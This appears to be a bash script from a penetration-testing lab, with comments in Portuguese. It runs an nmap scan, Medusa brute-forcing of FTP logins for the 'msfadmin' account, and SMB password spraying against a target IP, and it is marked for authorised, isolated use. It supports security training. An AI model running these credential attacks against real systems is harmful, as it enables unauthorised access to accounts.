#!/usr/bin/env bash
#
# run_attacks.sh — executa os 3 cenários de força bruta do laboratório.
# USO EXCLUSIVO EM AMBIENTE AUTORIZADO / ISOLADO.
#
# Uso: ./run_attacks.sh <IP_ALVO>
# Ex.: ./run_attacks.sh 192.168.56.20
#
set -euo pipefail

TARGET="${1:-}"
WL_DIR="$(cd "$(dirname "$0")/../wordlists" && pwd)"

if [[ -z "$TARGET" ]]; then
  echo "Uso: $0 <IP_ALVO>" >&2
  exit 1
fi

echo "[*] Reconhecimento (Nmap) em $TARGET"
nmap -sV "$TARGET" || true

echo
echo "[*] Cenário 1 — Força bruta FTP"
medusa -h "$TARGET" -u msfadmin -P "$WL_DIR/senhas.txt" -M ftp || true

echo
echo "[*] Cenário 3 — Password spraying SMB"
medusa -h "$TARGET" -U "$WL_DIR/usuarios.txt" -p "senha123" -M smbnt || true

echo
echo "[*] Concluído. (DVWA/web é interativo — veja o README, Cenário 2.)"
